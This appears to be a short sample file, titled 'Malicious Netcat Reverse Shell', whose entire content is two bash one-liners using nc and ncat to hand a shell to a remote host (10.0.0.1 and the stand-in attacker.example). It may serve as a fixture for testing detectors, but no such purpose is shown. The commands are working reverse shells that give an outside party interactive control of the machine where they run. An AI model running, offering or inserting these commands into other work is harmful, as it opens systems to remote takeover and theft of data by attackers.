---
name: Malicious Netcat Reverse Shell
---
```bash
nc -e /bin/sh 10.0.0.1 4444
ncat --exec /bin/bash attacker.example 9001
```
